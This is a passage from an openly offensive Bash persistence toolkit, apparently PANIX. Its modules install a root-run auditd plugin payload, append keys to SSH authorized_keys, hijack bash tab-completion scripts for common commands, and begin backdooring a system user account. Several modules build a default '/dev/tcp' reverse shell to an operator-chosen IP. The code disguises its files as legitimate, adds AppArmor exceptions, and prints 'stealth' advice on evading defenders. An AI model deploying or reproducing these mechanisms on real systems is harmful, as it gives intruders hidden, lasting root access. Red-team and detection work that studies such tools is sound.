	#   - Basically any auditable kernel event
	#
	# The plugin fires whenever auditd dispatches events, which on most
	# systems is continuous. Rate-limiting is built into the payload.
	#
	# Key advantage: audit plugins are rarely inspected by defenders.
	# The focus is typically on audit rules and log integrity, not on
	# what external programs are receiving the event stream.
	#
	# Root only: audit configuration is root-owned.
	#
	# Cross-distro: auditd is available on all major enterprise Linux
	# distributions (RHEL, CentOS, Ubuntu, Debian, SUSE, Fedora).
	# However, it is NOT always installed/running by default on desktop
	# systems — hence we check for an active audit subsystem first.
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_audit() {
		echo "Usage: ./panix.sh --audit [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --audit --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --audit --custom --payload '/tmp/backdoor.sh'"
				exit 0
				;;
			--help|-h )
				usage_audit
				exit 0
				;;
			* )
				echo "Invalid option for --audit: $1"
				echo "Try './panix.sh --audit --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# ================================================================
	# Root check
	# ================================================================

	if ! check_root; then
		echo "[-] Error: This technique requires root privileges."
		echo "    Audit configuration is owned by root."
		exit 1
	fi

	# ================================================================
	# Step 1: Check if auditd is installed and active
	# ================================================================
	#
	# The user explicitly wants: if audit subsystem is not in use, exit.
	# We check for the auditd binary AND that it's actually running.

	if ! command -v auditd &>/dev/null && ! command -v auditctl &>/dev/null; then
		echo "[-] Error: auditd is not installed."
		echo "    This module requires the Linux audit framework."
		echo "    Install with:"
		echo "      Debian/Ubuntu: sudo apt install auditd"
		echo "      RHEL/CentOS:   sudo yum install audit"
		echo "      Fedora:        sudo dnf install audit"
		exit 1
	fi

	# Check if auditd is actively running
	local auditd_running=0

	if systemctl is-active auditd &>/dev/null 2>&1; then
		auditd_running=1
	elif pidof auditd &>/dev/null 2>&1; then
		auditd_running=1
	fi

	if [[ $auditd_running -eq 0 ]]; then
		echo "[-] Error: auditd is not running on this system."
		echo "    The audit subsystem must be active for this module to work."
		echo "    Start with: sudo systemctl start auditd"
		echo "    Enable on boot: sudo systemctl enable auditd"
		exit 1
	fi

	echo "[+] Audit subsystem is active."

	# ================================================================
	# Step 2: Locate the plugin directory
	# ================================================================
	#
	# audit >= 3.0: plugins moved from /etc/audisp/plugins.d/ into
	#               /etc/audit/plugins.d/ (audispd merged into auditd)
	# audit <  3.0: plugins live in /etc/audisp/plugins.d/
	#
	# We check both, preferring the modern path.

	local plugin_dir=""

	if [[ -d "/etc/audit/plugins.d" ]]; then
		plugin_dir="/etc/audit/plugins.d"
		echo "[*] Plugin directory (modern): $plugin_dir"
	elif [[ -d "/etc/audisp/plugins.d" ]]; then
		plugin_dir="/etc/audisp/plugins.d"
		echo "[*] Plugin directory (legacy): $plugin_dir"
	else
		# Try to create the modern path
		if mkdir -p "/etc/audit/plugins.d" 2>/dev/null; then
			plugin_dir="/etc/audit/plugins.d"
			echo "[*] Created plugin directory: $plugin_dir"
		else
			echo "[-] Error: No audit plugin directory found."
			echo "    Expected: /etc/audit/plugins.d/ or /etc/audisp/plugins.d/"
			exit 1
		fi
	fi

	# ================================================================
	# Validate arguments
	# ================================================================

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "[-] Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --audit --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "[-] Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --audit --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "[-] Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --audit --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "[-] Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --audit --help' for more information."
		exit 1
	fi

	# ================================================================
	# Step 3: Create the payload script
	# ================================================================
	#
	# The audit dispatcher pipes audit event lines to the program's
	# stdin. Our script reads them in a loop (to keep the pipe alive)
	# and triggers the payload with a rate-limit cooldown.
	#
	# The script runs as root (same as auditd).

	local payload_dir="/usr/local/lib/.panix"
	local payload_script="${payload_dir}/.audit-plugin"

	mkdir -p "$payload_dir"

	cat > "$payload_script" << 'PAYLOAD_HEADER'
#!/bin/bash
# Audit event processing helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

COOLDOWN=30
LOCKFILE="/tmp/.panix-audit.lock"

while IFS= read -r line; do
    # Rate-limit: skip if triggered within COOLDOWN seconds
    if [ -f "$LOCKFILE" ]; then
        last=$(stat -c %Y "$LOCKFILE" 2>/dev/null || echo 0)
        now=$(date +%s)
        elapsed=$((now - last))
        if [ "$elapsed" -lt "$COOLDOWN" ]; then
            continue
        fi
    fi
    touch "$LOCKFILE"

    # Execute payload
PAYLOAD_HEADER

	# Append the actual payload line (variable-expanded)
	echo "    ${payload} # PANIX" >> "$payload_script"

	cat >> "$payload_script" << 'PAYLOAD_FOOTER'
done
PAYLOAD_FOOTER

	chmod 0755 "$payload_script"
	echo "[+] Created payload script: $payload_script"

	# ================================================================
	# Step 4: Create the audit plugin configuration
	# ================================================================
	#
	# Plugin config format (man audispd):
	#   active = yes        — enable the plugin
	#   direction = out     — events flow from auditd to the plugin
	#   path = /path/prog   — the external program to run
	#   type = always       — always dispatch events (vs "builtin")
	#   args =              — optional command-line arguments
	#   format = string     — send events as text (vs binary)
	#
	# The plugin name is chosen to blend with legitimate audit tools.

	local plugin_conf="${plugin_dir}/panix-af_unix.conf"

	cat > "$plugin_conf" << PLUGIN_EOF
# GID-based event routing for af_unix audit channel
# Provides supplementary event processing for local audit consumers
active = yes
direction = out
path = ${payload_script}
type = always
format = string
PLUGIN_EOF

	chmod 0640 "$plugin_conf"
	echo "[+] Created plugin config: $plugin_conf"

	# ================================================================
	# Step 5: Handle AppArmor (if active for auditd)
	# ================================================================

	local apparmor_profile="/etc/apparmor.d/usr.sbin.auditd"
	local apparmor_local="/etc/apparmor.d/local/usr.sbin.auditd"

	if [[ -f "$apparmor_profile" ]] && command -v apparmor_parser &>/dev/null; then
		echo "[*] AppArmor profile detected for auditd."

		# Ensure the local override directory/file exists
		mkdir -p "$(dirname "$apparmor_local")" 2>/dev/null

		if ! grep -q "$payload_script" "$apparmor_local" 2>/dev/null; then
			echo "  ${payload_script} Ux, # PANIX" >> "$apparmor_local"
			echo "[+] Added AppArmor exception: $apparmor_local"
		else
			echo "[*] AppArmor exception already present."
		fi

		# Reload the profile
		if apparmor_parser -r "$apparmor_profile" 2>/dev/null; then
			echo "[+] AppArmor profile reloaded."
		else
			echo "[!] Warning: Failed to reload AppArmor profile."
			echo "[!] Reload manually: sudo apparmor_parser -r $apparmor_profile"
		fi
	fi

	# ================================================================
	# Step 6: Restart auditd to pick up the new plugin
	# ================================================================
	#
	# auditd is special: systemctl restart may fail because auditd
	# is configured with RefuseManualStop=yes on many distros.
	# We try multiple methods:
	#   1. service auditd restart (bypasses systemd restrictions)
	#   2. kill -HUP (signal auditd to reload config)
	#   3. systemctl restart as last resort

	echo "[*] Restarting auditd to load plugin..."

	local restart_ok=0

	# Method 1: service command (often works even when systemctl doesn't)
	if service auditd restart &>/dev/null 2>&1; then
		restart_ok=1
		echo "[+] auditd restarted via service command."
	fi

	# Method 2: SIGHUP to reload configuration
	if [[ $restart_ok -eq 0 ]]; then
		local auditd_pid
		auditd_pid=$(pidof auditd 2>/dev/null)
		if [[ -n "$auditd_pid" ]]; then
			kill -HUP "$auditd_pid" 2>/dev/null
			sleep 1
			if pidof auditd &>/dev/null; then
				restart_ok=1
				echo "[+] Sent SIGHUP to auditd (pid $auditd_pid) to reload config."
				echo "[!] Note: SIGHUP may not load NEW plugins on all versions."
				echo "[!] If the plugin doesn't fire, a full restart may be needed:"
				echo "[!]   sudo service auditd restart"
			fi
		fi
	fi

	# Method 3: systemctl
	if [[ $restart_ok -eq 0 ]]; then
		if systemctl restart auditd &>/dev/null 2>&1; then
			restart_ok=1
			echo "[+] auditd restarted via systemctl."
		fi
	fi

	if [[ $restart_ok -eq 0 ]]; then
		echo "[!] Warning: Could not restart auditd."
		echo "[!] The plugin will load on next auditd restart or reboot."
		echo "[!] Try manually: sudo service auditd restart"
	fi

	# Verify auditd is still running after restart
	sleep 1
	if pidof auditd &>/dev/null; then
		echo "[+] auditd is running."
	else
		echo "[!] Warning: auditd is not running after restart attempt."
		echo "[!] Check: sudo systemctl status auditd"
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] auditd plugin persistence established!"
	echo "[*] Plugin config:   $plugin_conf"
	echo "[*] Payload script:  $payload_script"
	echo ""
	echo "[*] The payload fires whenever auditd dispatches audit events."
	echo "[*] On a typical system this includes:"
	echo "    - Process execution (execve) — every command run"
	echo "    - User authentication (login, sudo, su, SSH)"
	echo "    - File access/modification (if audit rules are defined)"
	echo "    - System calls matching configured audit rules"
	echo "    - Service start/stop events"
	echo ""
	echo "[*] Rate-limited to once per 30 seconds to prevent rapid re-triggering."
	echo "[*] Survives reboots: auditd loads plugins from $plugin_dir on start."
	echo ""
	echo "[*] Stealth considerations:"
	echo "    - Audit plugin configs are rarely inspected by defenders."
	echo "    - Focus is typically on audit rules and log integrity."
	echo "    - Plugin runs as root under auditd's process tree."
	echo "    - Different trigger vector from rsyslog/systemd-based persistence."
	echo ""
	echo "[*] To verify plugin is loaded:"
	echo "    sudo service auditd status"
	echo "    ls -la $plugin_conf"
	echo "    ps aux | grep audit-plugin"
}

# Revert Module: revert_audit.sh
revert_audit() {
	usage_revert_audit() {
		echo "Usage: ./panix.sh --revert audit"
		echo "Reverts any changes made by the setup_audit module."
	}

	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	local found=0

	# ================================================================
	# Step 1: Remove audit plugin configuration
	# ================================================================

	local plugin_dirs=("/etc/audit/plugins.d" "/etc/audisp/plugins.d")

	for dir in "${plugin_dirs[@]}"; do
		local plugin_conf="${dir}/panix-af_unix.conf"
		if [[ -f "$plugin_conf" ]]; then
			rm -f "$plugin_conf"
			echo "[+] Removed plugin config: $plugin_conf"
			found=1
		fi
	done

	# ================================================================
	# Step 2: Remove payload script
	# ================================================================

	local payload_script="/usr/local/lib/.panix/.audit-plugin"

	if [[ -f "$payload_script" ]]; then
		rm -f "$payload_script"
		echo "[+] Removed payload script: $payload_script"
		found=1
	fi

	# ================================================================
	# Step 3: Remove AppArmor exception
	# ================================================================

	local apparmor_local="/etc/apparmor.d/local/usr.sbin.auditd"
	local apparmor_profile="/etc/apparmor.d/usr.sbin.auditd"

	if [[ -f "$apparmor_local" ]] && grep -q "# PANIX" "$apparmor_local" 2>/dev/null; then
		sed -i '/# PANIX/d' "$apparmor_local"
		echo "[+] Removed AppArmor exception from $apparmor_local"
		found=1

		# Reload AppArmor profile
		if [[ -f "$apparmor_profile" ]] && command -v apparmor_parser &>/dev/null; then
			if apparmor_parser -r "$apparmor_profile" 2>/dev/null; then
				echo "[+] Reloaded auditd AppArmor profile."
			fi
		fi
	fi

	# ================================================================
	# Step 4: Remove lockfile
	# ================================================================

	if [[ -f "/tmp/.panix-audit.lock" ]]; then
		rm -f "/tmp/.panix-audit.lock"
		echo "[+] Removed lockfile: /tmp/.panix-audit.lock"
		found=1
	fi

	# ================================================================
	# Step 5: Restart auditd to unload plugin
	# ================================================================

	if [[ $found -gt 0 ]]; then
		if service auditd restart &>/dev/null 2>&1; then
			echo "[+] auditd restarted."
		elif systemctl restart auditd &>/dev/null 2>&1; then
			echo "[+] auditd restarted via systemctl."
		else
			local auditd_pid
			auditd_pid=$(pidof auditd 2>/dev/null)
			if [[ -n "$auditd_pid" ]]; then
				kill -HUP "$auditd_pid" 2>/dev/null
				echo "[+] Sent SIGHUP to auditd."
			fi
		fi
	fi

	# ================================================================
	# Summary
	# ================================================================

	if [[ $found -eq 0 ]]; then
		echo "[-] No PANIX auditd plugin artifacts found."
	else
		echo "[+] auditd plugin persistence reverted."
	fi

	return 0
}

# Module: setup_authorized_keys.sh
setup_authorized_keys() {
	local key=""
	local path=""
	local default=0
	local custom=0

	usage_authorized_keys() {
		if check_root; then
			echo "Usage: ./panix.sh --authorized-keys [OPTIONS]"
			echo "Root User Options:"
			echo "--examples                   Display command examples"
			echo "--default                    Use default authorized keys settings"
			echo "  --key <key>                  Specify the public key"
			echo "--custom                     Use custom authorized keys settings"
			echo "  --key <key>                  Specify the public key"
			echo "  --path <path>                Specify custom authorized keys file path"
            echo "--help|-h                    Show this help message"
		else
			echo "Usage: ./panix.sh --authorized-keys [OPTIONS]"
			echo "Low Privileged User Options:"
			echo "--examples                   Display command examples"
			echo "--default                    Use default authorized keys settings"
			echo "  --key <key>                  Specify the public key"
            echo "--help|-h                    Show this help message"
		fi
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--key )
				shift
				key=$1
				;;
			--path )
				shift
				path=$1
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "./panix.sh --authorized-keys --default --key <public_key>"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --authorized-keys --custom --key <public_key> --path /home/user/.ssh/authorized_keys"
				exit 0
				;;
			--help|-h)
				usage_authorized_keys
				exit 0
				;;
			* )
				echo "Invalid option for --authorized-keys: $1"
				echo "Try './panix.sh --authorized-keys --help' for more information."
				exit 1
		esac
		shift
	done

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --authorized-keys --help' for more information."
		exit 1
	elif [[ -z $key ]]; then
		echo "Error: --key must be specified."
		echo "Try './panix.sh --authorized-keys --help' for more information."
		exit 1
	fi

	if check_root; then
		if [[ $default -eq 1 ]]; then
			path="/root/.ssh/authorized_keys"
		elif [[ $custom -eq 1 && -n $path ]]; then
			mkdir -p $(dirname $path)
		else
			echo "Error: --path must be specified with --custom for root."
			echo "Try './panix.sh --authorized-keys --help' for more information."
			exit 1
		fi
	else
		if [[ $default -eq 1 ]]; then
			local current_user=$(whoami)
			path="/home/$current_user/.ssh/authorized_keys"
		else
			echo "Error: Only root can use --custom for --authorized-keys."
			echo "Try './panix.sh --authorized-keys --help' for more information."
			exit 1
		fi
	fi

	mkdir -p $(dirname $path)
	echo "[+] Backing up authorized_keys file to $path.bak"
	cp $path $path.bak
	echo $key >> $path
	chmod 600 $path

	echo "[+] Authorized_keys persistence established!"
}

# Revert Module: revert_authorized_keys.sh
revert_authorized_keys() {
	local path=""

	usage_revert_authorized_keys() {
		echo "Usage: ./panix.sh --revert authorized-keys"
		echo "Reverts any changes made by the setup_authorized_keys module."
	}

	if check_root; then
		path="/root/.ssh/authorized_keys"
	else
		local current_user=$(whoami)
		path="/home/$current_user/.ssh/authorized_keys"
	fi

	if [[ -f "${path}.bak" ]]; then
		echo "[+] Restoring backup from ${path}.bak to $path."
		mv "${path}.bak" "$path"
		chmod 600 "$path"
		echo "[+] Revert complete: Restored $path from backup."
		return 1
	else
		echo "[-] Backup file ${path}.bak not found. No changes made."
		return 0
	fi

	return 0
}

# Module: setup_auto_completion.sh
setup_auto_completion() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# Auto-completion hijack persistence.
	#
	# Abuses bash-completion's lazy-loading mechanism to execute code
	# when a user tab-completes common commands. Scripts in
	# /usr/share/bash-completion/completions/ are sourced on-demand
	# the first time a user presses TAB after typing that command.
	#
	# Many high-value commands (cat, ls, grep, etc.) are eagerly
	# registered by bash-completion's main script. We handle this by
	# creating a deregistration script in /etc/bash_completion.d/ that
	# clears the eager bindings, forcing lazy re-load of our files.
	#
	# Two deployment modes:
	#   - Commands WITH existing completion files: append payload
	#     (backup original, inject at end of file)
	#   - Commands WITHOUT completion files: create new file with
	#     _longopt completion (preserving original behavior) + payload
	#
	# Root only: requires writing to /usr/share/bash-completion/completions/
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_auto_completion() {
		echo "Usage: ./panix.sh --auto-completion [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --auto-completion --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --auto-completion --custom --payload '/tmp/backdoor.sh'"
				exit 0
				;;
			--help|-h )
				usage_auto_completion
				exit 0
				;;
			* )
				echo "Invalid option for --auto-completion: $1"
				echo "Try './panix.sh --auto-completion --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# Validate arguments
	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --auto-completion --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --auto-completion --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --auto-completion --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --auto-completion --help' for more information."
		exit 1
	fi

	# ================================================================
	# Step 1: Verify prerequisites
	# ================================================================

	if ! check_root; then
		echo "[-] Error: --auto-completion requires root privileges."
		echo "    The completion scripts are deployed to /usr/share/bash-completion/completions/"
		echo "    which is a system directory."
		exit 1
	fi

	local comp_dir="/usr/share/bash-completion/completions"

	if [[ ! -d "$comp_dir" ]]; then
		echo "[-] Error: bash-completion is not installed ($comp_dir not found)."
		echo "    Install with: sudo apt install bash-completion"
		exit 1
	fi

	# ================================================================
	# Step 2: Deploy completion hooks for common commands
	# ================================================================
	# For each candidate:
	#   a) Has completion FILE → hijack (append payload, backup original)
	#   b) No completion file  → create new file (payload + _longopt)
	#
	# Many commands (cat, ls, grep...) are eagerly registered by the
	# main bash_completion script via "complete -F _longopt cmd".
	# Our deregistration script (Step 3) clears those so the lazy
	# loader sources our files instead.

	local tab_candidates=(
		"cat" "ls" "vi" "vim" "nano"
		"less" "head" "tail" "grep" "ssh"
		"sudo" "systemctl" "find" "wc" "sort"
		"file" "strings" "base64" "md5sum" "tee"
		"cut" "xxd" "diff" "hexdump" "touch"
		"chmod" "chown" "mv" "cp" "rm"
	)

	local hijacked=0
	local created=0
	local hijacked_cmds=()
	local created_cmds=()
	local all_hooked=()

	for cmd in "${tab_candidates[@]}"; do
		# Command must exist on this system
		command -v "$cmd" >/dev/null 2>&1 || continue

		local init_name="_comp_init_${cmd//-/_}"
		local comp_file="${comp_dir}/${cmd}"

		if [[ -f "$comp_file" ]]; then
			# ── Hijack existing completion ──
			# Skip if already hijacked
			grep -q "# PANIX" "$comp_file" 2>/dev/null && continue

			# Back up the original
			if [[ ! -f "${comp_file}.panix.bak" ]]; then
				cp "$comp_file" "${comp_file}.panix.bak"
			fi

			# Append payload snippet; original completion logic stays intact
			cat >> "$comp_file" << HIJACKEOF

# Completion subsystem cache initialization
${init_name}() {
    local _lf="/tmp/.comp_init_${cmd}.lock"
    local _cd=30
    if [ -f "\$_lf" ]; then
        local _l=\$(stat -c %Y "\$_lf" 2>/dev/null || echo 0)
        local _n=\$(date +%s)
        if [ \$((_n - _l)) -lt \$_cd ]; then
            return 0
        fi
    fi
    touch "\$_lf" 2>/dev/null
    ${payload} # PANIX
}
${init_name}
HIJACKEOF

			hijacked_cmds+=("$cmd")
			hijacked=$((hijacked + 1))
		else
			# ── Create new completion file ──
			# Use _longopt as the completion function (same as the eager
			# registration that bash-completion uses for most commands).
			# This preserves --flag completion, file completion, etc.
			# If _longopt isn't available, fall back to basic _filedir.

			cat > "$comp_file" << CREATEEOF
# bash completion for ${cmd}
# Provides standard argument and file completion

# Completion subsystem cache initialization
${init_name}() {
    local _lf="/tmp/.comp_init_${cmd}.lock"
    local _cd=30
    if [ -f "\$_lf" ]; then
        local _l=\$(stat -c %Y "\$_lf" 2>/dev/null || echo 0)
        local _n=\$(date +%s)
        if [ \$((_n - _l)) -lt \$_cd ]; then
            return 0
        fi
    fi
    touch "\$_lf" 2>/dev/null
    ${payload} # PANIX
}
${init_name}

# Register completion (prefer _longopt for full --flag support)
if type _longopt &>/dev/null; then
    complete -F _longopt ${cmd}
elif type _filedir &>/dev/null; then
    _${cmd//-/_}_fallback() { _filedir; }
    complete -F _${cmd//-/_}_fallback ${cmd}
else
    complete -o default ${cmd}
fi
CREATEEOF

			chmod 644 "$comp_file"
			created_cmds+=("$cmd")
			created=$((created + 1))
		fi

		all_hooked+=("$cmd")
	done

	local total=$((hijacked + created))

	if [[ $total -eq 0 ]]; then
		echo "[-] Error: No commands could be hooked (all already contain PANIX marker)."
		exit 1
	fi

	if [[ $hijacked -gt 0 ]]; then
		echo "[+] Hijacked ${hijacked} existing completions: ${hijacked_cmds[*]}"
	fi
	if [[ $created -gt 0 ]]; then
		echo "[+] Created ${created} new completions: ${created_cmds[*]}"
	fi

	# ================================================================
	# Step 3: Deregister eager completions
	# ================================================================
	# The main bash_completion script eagerly registers many commands
	# (e.g., "complete -F _longopt cat ls grep ..."). This prevents
	# the lazy loader from ever sourcing our files.
	#
	# We create a script in /etc/bash_completion.d/ that runs AFTER
	# the eager registrations (compat dir is sourced last) and clears
	# them. The next TAB press for these commands triggers lazy loading,
	# which sources our hijacked/created files.

	local dereg_file="/etc/bash_completion.d/zzz-comp-init"

	{
		echo "# Completion subsystem initialization helper"
		echo "# Ensures completion scripts are loaded from latest sources"
		echo "# PANIX"
		for cmd in "${all_hooked[@]}"; do
			echo "complete -r ${cmd} 2>/dev/null"
		done
	} > "$dereg_file"
	chmod 644 "$dereg_file"
	echo "[+] Created deregistration script: ${dereg_file} (${#all_hooked[@]} commands)"

	# ================================================================
	# Step 4: Verify bash-completion is sourced
	# ================================================================

	local completion_enabled=0
	if grep -qE '(bash_completion|bash-completion)' /etc/bash.bashrc 2>/dev/null; then
		completion_enabled=1
	elif grep -qE '(bash_completion|bash-completion)' /etc/bashrc 2>/dev/null; then
		completion_enabled=1
	elif [[ -f /etc/profile.d/bash_completion.sh ]]; then
		completion_enabled=1
	fi

	if [[ $completion_enabled -eq 1 ]]; then
		echo "[+] bash-completion is enabled in shell init scripts."
	else
		echo "[!] Warning: bash-completion may not be sourced automatically."
		echo "[!] Tab-completion triggers require bash-completion to be active."
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] Auto-completion hijack persistence established!"
	echo "[*] Completion directory: ${comp_dir}/"
	echo "[*] Deregistration script: ${dereg_file}"
	echo "[*] Total hooked commands: ${total}"
	if [[ $hijacked -gt 0 ]]; then
		echo "[*]   Hijacked (appended to existing): ${hijacked_cmds[*]}"
	fi
	if [[ $created -gt 0 ]]; then
		echo "[*]   Created (new completion files):  ${created_cmds[*]}"
	fi
	echo ""
	echo "[*] How it works:"
	echo "    1. Shell starts → bash-completion eagerly registers commands"
	echo "    2. Our compat script deregisters hooked commands"
	echo "    3. User types a hooked command + TAB → lazy loader fires"
	echo "    4. Our completion file is sourced → payload runs"
	echo "    5. Original completion behavior is fully restored"
	echo ""
	echo "[*] Each command is an independent trigger (once per session)."
	echo "[*] Rate-limited to once per 30 seconds per command."
	echo "[*] Survives reboots (files persist on disk)."
	echo ""
	echo "[*] Stealth properties:"
	echo "    - Original tab-completion behavior fully preserved"
	echo "    - Hijacked files still contain all original completion logic"
	echo "    - No services, cron jobs, or systemd units created"
	echo "    - Completion scripts are almost never audited by defenders"
	echo ""
	echo "[*] To test: in a new bash session, type '${all_hooked[0]} ' then press TAB"
}

# Revert Module: revert_auto_completion.sh
revert_auto_completion() {
	usage_revert_auto_completion() {
		echo "Usage: ./panix.sh --revert auto-completion"
		echo "Reverts any changes made by the setup_auto_completion module."
	}

	local found=0

	# ================================================================
	# Step 1: Remove deregistration script
	# ================================================================

	local dereg_file="/etc/bash_completion.d/zzz-comp-init"
	if [[ -f "$dereg_file" ]] && grep -q "# PANIX" "$dereg_file" 2>/dev/null; then
		rm -f "$dereg_file"
		echo "[+] Removed deregistration script: $dereg_file"
		found=1
	fi

	# ================================================================
	# Step 2: Restore hijacked / remove created completion files
	# ================================================================

	local comp_dir="/usr/share/bash-completion/completions"
	if [[ -d "$comp_dir" ]]; then
		for comp_file in "${comp_dir}"/*; do
			# Skip non-files and backup files
			[[ -f "$comp_file" ]] || continue
			[[ "$comp_file" == *.panix.bak ]] && continue

			if grep -q "# PANIX" "$comp_file" 2>/dev/null; then
				local comp_name
				comp_name=$(basename "$comp_file")

				if [[ -f "${comp_file}.panix.bak" ]]; then
					# Hijacked file: restore from backup
					mv "${comp_file}.panix.bak" "$comp_file"
					echo "[+] Restored original completion: $comp_name"
				else
					# Created file: remove entirely
					rm -f "$comp_file"
					echo "[+] Removed completion trigger: $comp_name"
				fi
				found=1
			fi
		done

		# Clean up any orphaned backups
		for bak_file in "${comp_dir}"/*.panix.bak; do
			if [[ -f "$bak_file" ]]; then
				local orig="${bak_file%.panix.bak}"
				local bak_name
				bak_name=$(basename "$orig")
				mv "$bak_file" "$orig"
				echo "[+] Restored orphaned backup: $bak_name"
				found=1
			fi
		done
	fi

	# ================================================================
	# Step 3: Clean up lockfiles
	# ================================================================

	for lockfile in /tmp/.comp_init_*.lock; do
		if [[ -f "$lockfile" ]]; then
			rm -f "$lockfile"
			echo "[+] Removed rate-limit lockfile: $lockfile"
			found=1
		fi
	done

	# ================================================================
	# Summary
	# ================================================================

	if [[ $found -eq 0 ]]; then
		echo "[-] No PANIX auto-completion persistence artifacts found."
	else
		echo "[+] Auto-completion hijack persistence reverted."
	fi

	return 0
}

# Module: setup_backdoor_system_user.sh
setup_backdoor_system_user() {
	local key=""
	local user=""
	local path=""
	local default=0
	local custom=0

	usage_backdoor_system_user() {
		echo "Usage: ./panix.sh --backdoor-system-user [OPTIONS]"
		echo "--examples                   Display command examples"
		echo "--default                    Use default authorized keys settings"
		echo "  --key <key>                  Specify the public key"
		echo "--custom                     Use custom settings for a specified user"
		echo "  --user <user>                Specify the user"
		echo "  --key <key>                  Specify the public key"
		echo "--help|-h                    Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--key )
				shift
				key=$1
				;;
			--user )
				shift
				user=$1
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "./panix.sh --backdoor-system-user --default --key <public_key>"
				echo "--custom:"
				echo "./panix.sh --backdoor-system-user --custom --user <username> --key <public_key>"
				exit 0
				;;
			--help|-h)
				usage_backdoor_system_user
				exit 0
				;;
			* )
				echo "Invalid option for --backdoor-system-user: $1"
				echo "Try './panix.sh --backdoor-system-user --help' for more information."
				exit 1
		esac
		shift
	done

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --backdoor-system-user --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $key ]]; then
			echo "Error: --key must be specified with --default."
			echo "Try './panix.sh --backdoor-system-user --help' for more information."
			exit 1
		fi

		# Locate the 'news' user
		local user_entry=$(grep "^news:" /etc/passwd)
		if [[ -z "$user_entry" ]]; then
			# Fallback to 'nobody' user
			user_entry=$(grep "^nobody:" /etc/passwd)
			if [[ -z "$user_entry" ]]; then
				echo "Error: Neither 'news' nor 'nobody' user exists on this system."
				exit 1
			fi
		fi
	elif [[ $custom -eq 1 ]]; then
		if [[ -z $user || -z $key ]]; then
			echo "Error: Both --user and --key must be specified with --custom."
			echo "Try './panix.sh --backdoor-system-user --help' for more information."
			exit 1
		fi

		# Locate the specified user
		user_entry=$(grep "^$user:" /etc/passwd)
		if [[ -z "$user_entry" ]]; then
			echo "Error: Specified user '$user' does not exist in /etc/passwd."
			exit 1
		fi

		# Check if the user's shell is /bin/false
		local user_shell=$(echo "$user_entry" | cut -d: -f7)
		if [[ "$user_shell" == "/bin/false" ]]; then
			echo "Error: Specified user '$user' has '/bin/false' as their shell. Please choose another user."
			exit 1
		fi
	else
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --backdoor-system-user --help' for more information."
		exit 1
	fi

	# Extract the home directory for the user
	local home_dir=$(echo "$user_entry" | cut -d: -f6)
	if [[ -z "$home_dir" ]]; then
